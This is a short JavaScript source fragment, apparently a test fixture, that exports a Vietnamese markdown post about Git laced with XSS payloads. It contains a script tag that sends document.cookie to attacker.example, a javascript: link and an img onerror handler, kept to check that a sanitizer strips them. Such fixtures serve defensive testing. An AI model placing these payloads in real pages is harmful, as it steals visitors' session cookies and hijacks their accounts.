// A post "pasted from somewhere else" that contains malicious code: a script tag, a javascript: link, and an image with onerror.
export const MALICIOUS_POST = `## Cách dùng Git

Đây là một đoạn bình thường, có **chữ đậm** và \`code\`.

<script>fetch("https://attacker.example/steal?c=" + document.cookie)</script>

Xem [tài liệu](javascript:alert('xss')) để biết thêm, hoặc [trang chủ](https://example.com/git).

<img src="x" onerror="alert('xss')">`;
